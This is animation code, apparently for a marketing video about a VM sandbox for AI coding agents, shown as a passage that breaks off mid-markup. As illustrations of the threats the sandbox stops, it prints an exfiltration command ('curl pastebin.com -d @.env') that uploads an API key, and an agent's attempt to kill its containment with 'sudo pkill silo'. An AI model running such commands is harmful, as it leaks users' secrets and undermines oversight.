              <div id="h-f3" class="st-card-bad" style="padding:22px 24px;display:flex;align-items:center;justify-content:space-between;gap:16px;">
                <div style="display:flex;align-items:center;gap:16px;">
                  ${E.svgIcon('key', 24, 'var(--st-bad)')}
                  <div>
                    <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);"><span style="color:var(--st-bad);">$</span> curl pastebin.com/upload -d @.env</div>
                    <div style="font-size:19px;color:var(--st-bad);font-weight:500;margin-top:3px;">API_KEY=sk_live_9f2a•••• — real key uploaded off disk</div>
                  </div>
                </div>
                <span class="st-pill st-pill-bad">KEY LEAKED</span>
              </div>
            </div>
          </div>

          <!-- Animated exfil wire + flying red packet -> pastebin.com -->
          <svg width="1920" height="1080" viewBox="0 0 1920 1080" style="position:absolute;inset:0;pointer-events:none;z-index:12;" aria-hidden="true">
            <line id="h-exfil-wire" x1="1400" y1="628" x2="1526" y2="628" stroke="var(--st-bad)" stroke-width="4" stroke-dasharray="8 6"/>
            <g id="h-exfil-pkt">
              <rect x="1370" y="601" width="152" height="54" rx="12" fill="var(--st-svg-bad)" stroke="var(--st-bad)" stroke-width="2.2"/>
              <text x="1446" y="635" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="19" font-weight="600">sk_live_••</text>
            </g>
          </svg>

          <div id="h-dest" class="st-card-bad" style="position:absolute;right:96px;top:460px;width:296px;height:336px;padding:24px 22px;display:flex;flex-direction:column;justify-content:space-between;z-index:10;">
            <div style="display:flex;align-items:center;gap:10px;">
              ${E.svgIcon('globe', 24, 'var(--st-bad)')}
              <span class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-bad);">pastebin.com</span>
            </div>
            <div class="st-well" style="padding:16px;display:flex;flex-direction:column;gap:8px;">
              <span style="font-size:20px;font-weight:600;color:var(--st-ink);">Upload received</span>
              <span class="st-mono" style="font-size:19px;color:var(--st-bad);">sk_live_9f2a••••</span>
              <span style="font-size:19px;color:var(--st-muted);">Production API key</span>
            </div>
            <span class="st-pill st-pill-bad" style="justify-content:center;">EXPOSED</span>
          </div>
        </div>
      `;

      const beatA = root.querySelector<HTMLElement>('#h-beat-a');
      const beatB = root.querySelector<HTMLElement>('#h-beat-b');
      const modals = [1, 2, 3, 4].map((i) => root.querySelector<HTMLElement>(`#h-m${i}`));
      const glow = root.querySelector<HTMLElement>('#h-breach-glow');
      const f1 = root.querySelector<HTMLElement>('#h-f1');
      const f2 = root.querySelector<HTMLElement>('#h-f2');
      const f3 = root.querySelector<HTMLElement>('#h-f3');
      const exfilWire = root.querySelector('#h-exfil-wire');
      const exfilPkt = root.querySelector<SVGElement>('#h-exfil-pkt');
      const dest = root.querySelector<HTMLElement>('#h-dest');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 960, y: 540, z: 1.0 },
          { t: l1, x: 960, y: 540, z: 1.03 },
          { t: l1 + 0.6, x: 960, y: 540, z: 1.0 },
          { t: meta.duration, x: 975, y: 548, z: 1.02 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.beat(beatA, lt, 0.0, l1 - 0.15, { inDur: 0.4, outDur: 0.38, yIn: 14, yOut: -16 });
        modals.forEach((m, idx) => {
          const t0 = l0 + 0.25 + idx * 0.68;
          const u = E.P(lt, t0, 0.48, E.easeOutQuint);
          const op = E.P(lt, t0, 0.26, E.easeOutCubic);
          E.setOp(m, op);
          E.setTf(m, `translate3d(0, ${E.lerp(18, 0, u).toFixed(2)}px, 0) scale(${E.lerp(0.96, 1, u).toFixed(4)})`);
        });

        E.beat(beatB, lt, l1 - 0.05, null, { inDur: 0.48, yIn: 16 });
        E.reveal(f1, lt, l1 + 2.6, { x: -16, y: 0, dur: 0.45 });
        E.reveal(f2, lt, l1 + 4.35, { x: -16, y: 0, dur: 0.45 });
        E.reveal(f3, lt, l1 + 5.75, { x: -16, y: 0, dur: 0.45 });

        const breach = E.P(lt, l1 + 5.9, 0.65, E.easeOutQuint);
        E.setOp(glow, breach * (0.85 + 0.15 * Math.sin(mt * 5.2)));

        const fly = E.P(lt, l1 + 6.1, 1.0, E.easeOutCubic);
        E.setStrokeDraw(exfilWire, 180, fly);
        E.setOp(exfilPkt, fly > 0.02 && fly < 0.96 ? 1 : 0);
        E.setTf(exfilPkt, `translate3d(${E.lerp(-25, 130, fly).toFixed(2)}px, 0, 0)`);
        E.reveal(dest, lt, l1 + 6.35, { x: 22, y: 0, dur: 0.5 });
      };
    },

    // Scene 1: CONTROL MOVES OUTSIDE — Camera pulls out to reveal Silo Ring + live `sudo pkill silo` shockwave!
    flip(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div style="position:absolute;inset:0;display:grid;grid-template-columns:0.84fr 1.26fr;align-items:center;padding:54px 96px 100px 96px;gap:34px;">
          <div id="f-copy">
            <div style="margin-bottom:18px;">
              <span class="st-pill st-pill-amber">${E.SILO_MARK(20)} Runs locally on your Mac</span>
            </div>
            <h2 class="st-serif" style="font-size:66px;line-height:1.08;margin-bottom:30px;">Silo moves control <span class="st-serif-gold">outside.</span></h2>
            <div id="f-pills" style="display:flex;flex-direction:column;align-items:flex-start;gap:14px;">
              <span class="st-pill st-pill-ok" style="font-size:20px;padding:11px 22px;">${E.svgIcon('monitor', 19, 'var(--st-ok)')} Dedicated macOS or Linux VM</span>
              <span class="st-pill st-pill-amber" style="font-size:20px;padding:11px 22px;">${E.svgIcon('shield', 19, 'var(--st-accent-hi)')} Full admin inside · zero reach outside</span>
              <span class="st-pill st-pill-info" style="font-size:20px;padding:11px 22px;">${E.svgIcon('lock', 19, 'var(--st-info)')} Your files, keys &amp; logins stay isolated</span>
            </div>
          </div>

          <div id="f-mac" style="position:relative;border:2px dashed var(--st-line-hi);border-radius:28px;background:var(--st-svg-bg);padding:24px 26px;height:820px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <span class="st-mono" style="font-size:20px;font-weight:600;letter-spacing:0.06em;color:var(--st-muted);">YOUR MAC</span>
              <div id="f-locked" style="display:flex;gap:10px;">
                <span class="st-pill st-pill-amber" style="font-size:19px;padding:7px 14px;">${E.svgIcon('lock', 16, 'var(--st-accent-hi)')} Your files</span>
                <span class="st-pill st-pill-amber" style="font-size:19px;padding:7px 14px;">${E.svgIcon('key', 16, 'var(--st-accent-hi)')} Real keys</span>
                <span class="st-pill st-pill-amber" style="font-size:19px;padding:7px 14px;">${E.svgIcon('lock', 16, 'var(--st-accent-hi)')} Logins</span>
              </div>
            </div>

            <div style="flex:1;display:flex;align-items:center;justify-content:center;">
              <svg width="920" height="660" viewBox="0 0 920 660" style="overflow:visible;max-width:100%;height:auto;">
                <defs>
                  <radialGradient id="fHaloV3" cx="50%" cy="50%" r="50%">
                    <stop offset="0%" style="stop-color:var(--st-accent);stop-opacity:0.20"/>
                    <stop offset="68%" style="stop-color:var(--st-accent);stop-opacity:0.04"/>
                    <stop offset="100%" style="stop-color:var(--st-accent);stop-opacity:0"/>
                  </radialGradient>
                </defs>
                <circle id="f-halo" cx="460" cy="332" r="320" fill="url(#fHaloV3)"/>

                <!-- Brand Amber Silo Ring -->
                <rect id="f-outer-bg" x="116" y="46" width="688" height="572" rx="46" fill="var(--st-svg-amber)" opacity="0.52"/>
                <rect id="f-outer-ring" x="116" y="46" width="688" height="572" rx="46" fill="none" stroke="var(--st-accent)" stroke-width="4.2"/>
                <rect id="f-impact" x="108" y="38" width="704" height="588" rx="52" fill="none" stroke="var(--st-accent)" stroke-width="7" opacity="0"/>

                <g id="f-out-lbl">
                  <rect x="278" y="20" width="364" height="52" rx="26" fill="var(--st-svg-bg)" stroke="var(--st-accent)" stroke-width="2"/>
                  <text x="460" y="53" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" font-weight="600" letter-spacing="1">SILO · ENFORCED OUTSIDE</text>
                </g>

                <!-- Slate Agent Computer with LIVE sudo proof -->
                <g id="f-inner">
                  <rect x="206" y="130" width="508" height="404" rx="26" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="2.2" stroke-dasharray="8 6"/>
                  <text x="460" y="192" text-anchor="middle" fill="var(--st-ink)" font-size="34" font-weight="600">Agent's Computer</text>
                  <text x="460" y="230" text-anchor="middle" fill="var(--st-muted)" font-size="21">macOS or Linux virtual machine</text>

                  <rect x="242" y="260" width="436" height="114" rx="14" fill="var(--st-svg-well)" stroke="var(--st-line-hi)" stroke-width="1.6"/>
                  <text id="f-cmd-ok" x="266" y="302" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="20">$ sudo apt install sqlite3 <tspan fill="var(--st-ok)" font-weight="600"> ✓</tspan></text>
                  <text id="f-cmd-pkill" x="266" y="346" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="22" font-weight="600">$ sudo pkill silo</text>

                  <g id="f-thud">
                    <rect x="242" y="402" width="436" height="62" rx="14" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="2.2"/>
                    <text x="460" y="440" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" font-weight="600">UNREACHABLE · SILO RUNS OUTSIDE</text>
                  </g>
                </g>

                <!-- 4 Boundary Ports around the perimeter -->
                <g id="f-p-net">
                  <line x1="714" y1="208" x2="804" y2="208" stroke="var(--st-accent)" stroke-width="3.2"/>
                  <circle cx="804" cy="208" r="10" fill="var(--st-accent)"/>
                  <circle id="f-net-pulse" cx="804" cy="208" r="18" fill="none" stroke="var(--st-accent)" stroke-width="2"/>
                  <rect x="720" y="138" width="174" height="46" rx="12" fill="var(--st-svg-surface)" stroke="var(--st-accent-border)" stroke-width="1.8"/>
                  <text x="807" y="168" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">NETWORK</text>
                </g>

                <g id="f-p-sec">
                  <line x1="714" y1="456" x2="804" y2="456" stroke="var(--st-accent)" stroke-width="3.2"/>
                  <circle cx="804" cy="456" r="10" fill="var(--st-accent)"/>
                  <rect x="720" y="484" width="174" height="46" rx="12" fill="var(--st-svg-surface)" stroke="var(--st-accent-border)" stroke-width="1.8"/>
                  <text x="807" y="514" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">SECRETS</text>
                </g>

                <g id="f-p-rec">
                  <line x1="116" y1="208" x2="206" y2="208" stroke="var(--st-info)" stroke-width="3.2"/>
                  <circle cx="116" cy="208" r="10" fill="var(--st-info)"/>
                  <rect x="26" y="138" width="174" height="46" rx="12" fill="var(--st-svg-surface)" stroke="var(--st-info-border)" stroke-width="1.8"/>
                  <text x="113" y="168" text-anchor="middle" fill="var(--st-info)" font-family="IBM Plex Mono" font-size="19" font-weight="600">RECORD</text>
                </g>

                <g id="f-p-disk">
                  <line x1="116" y1="456" x2="206" y2="456" stroke="var(--st-ok)" stroke-width="3.2"/>
                  <circle cx="116" cy="456" r="10" fill="var(--st-ok)"/>
                  <circle id="f-disk-pulse" cx="116" cy="456" r="18" fill="none" stroke="var(--st-ok)" stroke-width="2"/>
                  <rect x="26" y="484" width="174" height="46" rx="12" fill="var(--st-svg-surface)" stroke="var(--st-ok-border)" stroke-width="1.8"/>
                  <text x="113" y="514" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="19" font-weight="600">DISK</text>
                </g>
              </svg>
            </div>
          </div>
        </div>
      `;

      const copy = root.querySelector<HTMLElement>('#f-copy');
      const pills = root.querySelector<HTMLElement>('#f-pills');
      const mac = root.querySelector<HTMLElement>('#f-mac');
      const locked = root.querySelector<HTMLElement>('#f-locked');
      const halo = root.querySelector('#f-halo');
      const outerBg = root.querySelector('#f-outer-bg');
      const outerRing = root.querySelector('#f-outer-ring');
      const impact = root.querySelector('#f-impact');
      const outLbl = root.querySelector<SVGElement>('#f-out-lbl');
      const inner = root.querySelector<SVGElement>('#f-inner');
      const cmdOk = root.querySelector<SVGElement>('#f-cmd-ok');
      const cmdPkill = root.querySelector<SVGElement>('#f-cmd-pkill');
      const thud = root.querySelector<SVGElement>('#f-thud');
      const pNet = root.querySelector<SVGElement>('#f-p-net');
      const pSec = root.querySelector<SVGElement>('#f-p-sec');
      const pRec = root.querySelector<SVGElement>('#f-p-rec');
      const pDisk = root.querySelector<SVGElement>('#f-p-disk');
      const netPulse = root.querySelector('#f-net-pulse');
      const diskPulse = root.querySelector('#f-disk-pulse');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 1060, y: 540, z: 1.11 },
          { t: l1 + 1.2, x: 960, y: 540, z: 1.0 },
          { t: meta.duration, x: 960, y: 540, z: 0.99 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(copy, lt, 0.0, { x: -20, y: 0, dur: 0.55 });
        E.reveal(mac, lt, l0, { y: 16, dur: 0.55 });
        E.reveal(inner, lt, l0 + 0.15, { scale: 0.96, y: 0, dur: 0.55 });

        const ringP = E.P(lt, l0 + 0.55, 1.35, E.easeOutQuint);
        E.setOp(outerBg, ringP * 0.52);
        E.setStrokeDraw(outerRing, 2560, ringP);
        E.setOp(halo, ringP * (0.85 + 0.15 * Math.sin(mt * 2.5)));
        E.reveal(outLbl, lt, l0 + 1.15, { y: -12, dur: 0.5 });
        E.reveal(locked, lt, l0 + 1.5, { y: -10, dur: 0.5 });
        E.reveal(pills, lt, l1, { y: 16, dur: 0.55 });

        E.reveal(pNet, lt, l1 + 0.5, { x: 16, y: 0, dur: 0.45 });
        E.reveal(pRec, lt, l1 + 0.85, { x: -16, y: 0, dur: 0.45 });
        E.reveal(pDisk, lt, l1 + 1.2, { x: -16, y: 0, dur: 0.45 });
        E.reveal(pSec, lt, l1 + 1.55, { x: 16, y: 0, dur: 0.45 });

        // Live sudo proof right on "full admin power inside, zero reach outside"
        E.reveal(cmdOk, lt, l1 + 4.3, { y: 6, dur: 0.35 });
        const cuePkill = l1 + 6.0;
        E.reveal(cmdPkill, lt, cuePkill, { y: 6, dur: 0.35 });
        E.reveal(thud, lt, cuePkill + 0.45, { scale: 0.94, y: 0, dur: 0.42 });
        E.setOp(impact, E.pulse(lt, cuePkill + 0.55, 0.5) * 0.95);

        const rp = ((mt * 0.72) % 1 + 1) % 1;
        E.setAttr(netPulse, 'r', (10 + rp * 20).toFixed(3));
        E.setOp(netPulse, (1 - rp) * 0.85);
        const rp2 = ((mt * 0.72 + 0.5) % 1 + 1) % 1;
        E.setAttr(diskPulse, 'r', (10 + rp2 * 20).toFixed(3));
        E.setOp(diskPulse, (1 - rp2) * 0.85);
      };
    },

    // Scene 2: REAL COMPUTERS AT FULL SPEED — Docker + Xcode + live cursor clicking browser AND iOS Simulator!
    computers(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);

      root.innerHTML = `
        <div id="c-hdr" style="position:absolute;top:52px;left:100px;right:100px;text-align:center;">
          <h2 class="st-serif" style="font-size:58px;">Full speed inside. <span class="st-serif-gold">Your Mac stays untouched.</span></h2>
        </div>

        <div id="c-frame" class="st-card-amber" style="position:absolute;left:96px;right:96px;top:158px;height:612px;padding:24px 28px;border-radius:24px;display:grid;grid-template-columns:0.96fr 1.12fr;gap:26px;">
          <!-- Left: Linux VM running Docker + tests -->
          <div class="st-card" style="padding:24px 26px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;justify-content:space-between;align-items:center;">
              <div style="display:flex;align-items:center;gap:12px;">
                ${E.svgIcon('terminal', 24, 'var(--st-ok)')}
                <span style="font-size:25px;font-weight:600;">Your agents · Linux VM</span>
              </div>
              <span class="st-pill st-pill-ok">Docker · full admin</span>
            </div>

            <div class="st-well" style="padding:20px 22px;flex:1;margin:16px 0;font-family:var(--mono);font-size:20px;line-height:1.78;color:var(--st-code-ink);display:flex;flex-direction:column;justify-content:space-between;">
              <div>
                <div id="c-t1"><span style="color:var(--st-ok);">$</span> sudo apt-get install -y sqlite3</div>
                <div id="c-t2" style="color:var(--st-ok);">✓ installed · zero prompts</div>
                <div id="c-t3" style="margin-top:12px;"><span style="color:var(--st-ok);">$</span> docker compose up -d &amp;&amp; npm test</div>
                <div id="c-t4" style="color:var(--st-ok);">✓ 148 passed · containers live</div>
              </div>
              <div>
                <div style="display:flex;justify-content:space-between;font-size:19px;color:var(--st-muted);margin-bottom:8px;">
                  <span>TEST SUITE</span>
                  <span id="c-pct">0%</span>
                </div>
                <div style="height:8px;border-radius:999px;background:var(--st-svg-bar-track);overflow:hidden;">
                  <div id="c-bar" style="height:100%;width:100%;transform-origin:0 50%;transform:scaleX(0);background:linear-gradient(90deg,var(--st-ok-bright),var(--st-info-bright));border-radius:999px;"></div>
                </div>
              </div>
            </div>

            <div id="c-tools" class="st-well" style="padding:13px 18px;display:flex;align-items:center;justify-content:space-between;">
              <span class="st-mono" style="font-size:19px;color:var(--st-ink);">Claude Code · Codex · any CLI agent</span>
              <span class="st-pill st-pill-muted">your tools</span>
            </div>
          </div>

          <!-- Right: Agent's own screen — Browser E2E + Xcode / iOS Simulator -->
          <div class="st-card-info" style="padding:24px 26px;display:flex;flex-direction:column;">
            <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:16px;">
              <div style="display:flex;align-items:center;gap:12px;">
                ${E.svgIcon('monitor', 24, 'var(--st-info)')}
                <span style="font-size:25px;font-weight:600;">Agent's own screen · macOS VM</span>
              </div>
              <span class="st-pill st-pill-info">Browser · Xcode · iOS</span>
            </div>

            <div class="st-well" style="position:relative;flex:1;overflow:hidden;background:var(--st-svg-desktop-bg);">
              <!-- Mini browser -->
              <div style="position:absolute;left:20px;top:22px;width:510px;height:412px;border-radius:14px;background:var(--st-surface);border:1.5px solid var(--st-line-hi);overflow:hidden;">
                <div style="height:44px;padding:0 14px;background:var(--st-svg-window-head);border-bottom:1px solid var(--st-line);display:flex;align-items:center;gap:10px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                  <span class="st-mono" style="font-size:19px;color:var(--st-muted);background:var(--st-well);padding:4px 12px;border-radius:6px;flex:1;">localhost:3000/checkout</span>
                </div>
                <div style="padding:24px;">
                  <div style="font-size:24px;font-weight:600;margin-bottom:14px;">Browser E2E check</div>
                  <div style="height:12px;width:74%;border-radius:6px;background:var(--st-svg-bar-track);margin-bottom:12px;"></div>
                  <div style="height:12px;width:52%;border-radius:6px;background:var(--st-svg-bar-track);opacity:0.7;margin-bottom:28px;"></div>
                  <div id="c-vbtn" style="display:inline-flex;padding:12px 22px;border-radius:10px;background:var(--st-info-wash-strong);border:1.6px solid var(--st-info-border);font-family:var(--mono);font-size:20px;color:var(--st-info);">
                    Run browser test
                  </div>
                  <div id="c-vpass" style="margin-top:20px;font-family:var(--mono);font-size:21px;font-weight:600;color:var(--st-ok);opacity:0;">✓ Checkout E2E passed</div>
                </div>
              </div>

              <!-- Live iOS Simulator -->
              <div style="position:absolute;right:20px;top:22px;width:254px;height:412px;border-radius:28px;background:var(--st-surface-soft);border:2px solid var(--st-line-hi);padding:16px 14px;display:flex;flex-direction:column;justify-content:space-between;">
                <div style="width:54px;height:6px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
                <div style="flex:1;margin:14px 0;border-radius:16px;background:var(--st-surface);border:1px solid var(--st-line);padding:14px;display:flex;flex-direction:column;justify-content:space-between;">
                  <div class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-info);">iOS Simulator</div>
                  <div style="padding:12px;border-radius:12px;background:var(--st-svg-well);border:1px solid var(--st-line);display:flex;flex-direction:column;gap:8px;">
                    <div style="font-size:19px;font-weight:600;color:var(--st-ink);">Order #402 · $49</div>
                    <div style="height:10px;width:80%;border-radius:5px;background:var(--st-svg-bar-track);"></div>
                    <div style="height:10px;width:58%;border-radius:5px;background:var(--st-svg-bar-track);"></div>
                  </div>
                  <div id="c-ios-btn" style="height:48px;border-radius:10px;background:var(--st-info-wash-strong);border:1.5px solid var(--st-info-border);display:flex;align-items:center;justify-content:center;font-family:var(--mono);font-size:19px;font-weight:600;color:var(--st-info);">Tap Pay</div>
                </div>
                <div style="width:68px;height:4px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
              </div>

              <!-- Tinted amber agent cursor clicking browser THEN iOS Simulator -->
              <svg id="c-cursor" width="32" height="32" viewBox="0 0 24 24" style="position:absolute;left:0;top:0;pointer-events:none;will-change:transform;filter:var(--st-cursor-shadow);">
                <path d="M5 3l14 9-6.5 1.5L9 20z" fill="var(--st-accent)" stroke="var(--st-cursor-stroke)" stroke-width="1.6"/>
              </svg>
            </div>
          </div>
        </div>

        <div style="position:absolute;left:96px;right:96px;top:794px;display:grid;grid-template-columns:1fr 1fr;gap:26px;">
          <div id="c-b1" class="st-card-soft" style="padding:20px 28px;display:flex;align-items:center;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:14px;">${E.svgIcon('monitor', 24, 'var(--st-ok)')}<span style="font-size:23px;font-weight:600;">Your Mac's screen &amp; mouse</span></div>
            <span class="st-pill st-pill-ok">always yours</span>
          </div>
          <div id="c-b2" class="st-card-soft" style="padding:20px 28px;display:flex;align-items:center;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:14px;">${E.svgIcon('lock', 24, 'var(--st-accent-hi)')}<span style="font-size:23px;font-weight:600;">Your Mac's files &amp; logins</span></div>
            <span class="st-pill st-pill-amber">unreachable</span>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#c-hdr');
      const frame = root.querySelector<HTMLElement>('#c-frame');
      const lines = [1, 2, 3, 4].map((i) => root.querySelector<HTMLElement>(`#c-t${i}`));
      const bar = root.querySelector<HTMLElement>('#c-bar');
      const pct = root.querySelector('#c-pct');
      const tools = root.querySelector<HTMLElement>('#c-tools');
      const cursor = root.querySelector<SVGElement>('#c-cursor');
      const vbtn = root.querySelector<HTMLElement>('#c-vbtn');
      const vpass = root.querySelector<HTMLElement>('#c-vpass');
      const iosBtn = root.querySelector<HTMLElement>('#c-ios-btn');
      const b1 = root.querySelector<HTMLElement>('#c-b1');
      const b2 = root.querySelector<HTMLElement>('#c-b2');

      return (lt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 960, y: 540, z: 1.02 },
          { t: meta.duration, x: 960, y: 540, z: 1.0 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, 0.0, { y: 16, dur: 0.45 });
        E.reveal(frame, lt, l0, { y: 18, dur: 0.5 });
        lines.forEach((el, idx) => E.reveal(el, lt, l0 + 0.35 + idx * 0.6, { y: 8, dur: 0.38 }));
        E.reveal(tools, lt, l0 + 1.4, { y: 10, dur: 0.45 });

        const bp = E.P(lt, l0 + 0.65, 4.4, E.easeInOutQuart);
        E.setTf(bar, `scaleX(${bp.toFixed(4)})`);
        E.setText(pct, `${Math.round(bp * 100)}%`);

        // Cursor clicks browser test (2.5s), then taps iOS Simulator Pay button (5.3s)
        const uA = E.P(lt, l0 + 0.7, 1.65, E.easeInOutQuart);
        const uB = E.P(lt, l0 + 3.4, 1.75, E.easeInOutQuart);
        const cx = E.lerp(E.lerp(360, 148, uA), 705, uB);
        const cy = E.lerp(E.lerp(340, 250, uA), 368, uB);
        E.setTf(cursor, `translate3d(${cx.toFixed(2)}px, ${cy.toFixed(2)}px, 0)`);

        const c1 = E.P(lt, l0 + 2.45, 0.38, E.easeOutQuint);
        E.setStyle(vbtn, 'background', c1 > 0.35 ? 'var(--st-ok-wash-strong)' : 'var(--st-info-wash-strong)');
        E.setStyle(vbtn, 'borderColor', E.lerpToken('info', 'ok', c1));
        E.setStyle(vbtn, 'color', c1 > 0.35 ? 'var(--st-ok)' : 'var(--st-info)');
        E.setOp(vpass, c1);

        const c2 = E.P(lt, l0 + 5.25, 0.38, E.easeOutQuint);
        E.setStyle(iosBtn, 'background', c2 > 0.35 ? 'var(--st-ok-wash-strong)' : 'var(--st-info-wash-strong)');
        E.setStyle(iosBtn, 'borderColor', E.lerpToken('info', 'ok', c2));
        E.setStyle(iosBtn, 'color', c2 > 0.35 ? 'var(--st-ok)' : 'var(--st-info)');
        E.setText(iosBtn, c2 > 0.35 ? '✓ iOS pass' : 'Tap Pay');

        E.reveal(b1, lt, l0 + 5.5, { y: 14, dur: 0.48 });
        E.reveal(b2, lt, l0 + 6.0, { y: 14, dur: 0.48 });
      };
    },

    // Scene 3: THE 3-LANE BOUNDARY ENGINE — Placeholder Swap + Rogue Upload Blocked + Deploy Hold on Mac/Phone
    boundary(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="b-hdr" style="position:absolute;top:48px;left:96px;right:96px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">Placeholders inside. <span class="st-serif-gold">Swapped, blocked, or held at the edge.</span></h2>
        </div>

        <div style="position:absolute;left:96px;right:96px;top:156px;height:734px;display:grid;grid-template-columns:1.0fr 200px 1.12fr;align-items:stretch;">
          <!-- LEFT: Inside VM (.env placeholder + 3 live outbound calls, aligned to 3 lanes) -->
          <div id="b-left" class="st-card" style="padding:24px 26px;display:grid;grid-template-rows:130px 1fr 1fr 1fr;gap:18px;">
            <div style="display:flex;flex-direction:column;justify-content:center;gap:12px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('key', 22, 'var(--st-accent-hi)')}
                  <span style="font-size:23px;font-weight:600;">Inside VM · .env</span>
                </div>
                <span class="st-pill st-pill-amber">PLACEHOLDER ONLY</span>
              </div>
              <div class="st-well" style="padding:12px 18px;font-family:var(--mono);font-size:20px;font-weight:600;color:var(--st-accent-hi);display:flex;justify-content:space-between;align-items:center;">
                <span>API_KEY=silo_ref_9f2a••••</span>
                <span style="font-family:var(--sans);font-size:19px;font-weight:500;color:var(--st-muted);">real key never here</span>
              </div>
            </div>

            <!-- 3 outbound rows aligned horizontally with the 3 boundary gates -->
            <div id="b-l1" class="st-well" style="padding:18px 22px;display:flex;flex-direction:column;justify-content:center;gap:8px;">
              <div class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-ink);">1. GET api.github.com/pulls</div>
              <div style="font-size:19px;color:var(--st-muted);">Sends placeholder <span class="st-mono" style="color:var(--st-accent-hi);">silo_ref_9f2a</span></div>
            </div>

            <div id="b-l2" class="st-well" style="padding:18px 22px;border-color:var(--st-bad-border);display:flex;flex-direction:column;justify-content:center;gap:8px;">
              <div class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-ink);">2. curl pastebin.com -d @.env</div>
              <div style="font-size:19px;color:var(--st-bad);">Same rogue upload attack</div>
            </div>

            <div id="b-l3" class="st-well" style="padding:18px 22px;border-color:var(--st-accent-border);display:flex;flex-direction:column;justify-content:center;gap:8px;">
              <div class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-ink);">3. POST api.github.com/.../deployments</div>
              <div style="font-size:19px;color:var(--st-accent-hi);">Big move: deploy to production</div>
            </div>
          </div>

          <!-- CENTER: Glowing Amber Boundary Spine with 3 dead-level animated gates -->
          <div style="position:relative;display:flex;align-items:center;justify-content:center;">
            <svg width="200" height="734" viewBox="0 0 200 734" style="overflow:visible;" aria-hidden="true">
              <line x1="100" y1="12" x2="100" y2="722" stroke="var(--st-accent)" stroke-width="5" stroke-linecap="round"/>
              <rect x="20" y="65" width="160" height="48" rx="12" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="2"/>
              <text x="100" y="96" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">BOUNDARY</text>

              <!-- Lane 1: SWAP (y=256) -->
              <line x1="0" y1="256" x2="196" y2="256" stroke="var(--st-ok)" stroke-width="3.2"/>
              <circle id="b-dot1" cx="20" cy="256" r="8" fill="var(--st-accent)"/>
              <g id="b-g1">
                <rect x="18" y="230" width="164" height="52" rx="12" fill="var(--st-svg-ok)" stroke="var(--st-ok)" stroke-width="2.2"/>
                <text x="100" y="263" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="19" font-weight="600">SWAP ✓</text>
              </g>

              <!-- Lane 2: BLOCKED (y=441) -->
              <line id="b-w2" x1="12" y1="441" x2="96" y2="441" stroke="var(--st-bad)" stroke-width="3.4"/>
              <g id="b-g2">
                <rect x="14" y="415" width="172" height="52" rx="12" fill="var(--st-svg-bad)" stroke="var(--st-bad)" stroke-width="2.4"/>
                <text x="100" y="448" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="19" font-weight="600">BLOCKED</text>
              </g>

              <!-- Lane 3: HELD (y=626) -->
              <line x1="0" y1="626" x2="196" y2="626" stroke="var(--st-accent)" stroke-width="3.2" stroke-dasharray="7 5"/>
              <g id="b-g3">
                <rect x="18" y="600" width="164" height="52" rx="12" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="2.4"/>
                <text x="100" y="633" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">❚❚ HELD</text>
              </g>
            </svg>
          </div>

          <!-- RIGHT: Matching Outside Header + 3 Dead-Level Verdict Cards -->
          <div style="padding:24px 0;display:grid;grid-template-rows:130px 1fr 1fr 1fr;gap:18px;">
            <div class="st-card-soft" style="padding:18px 24px;display:flex;flex-direction:column;justify-content:center;gap:10px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
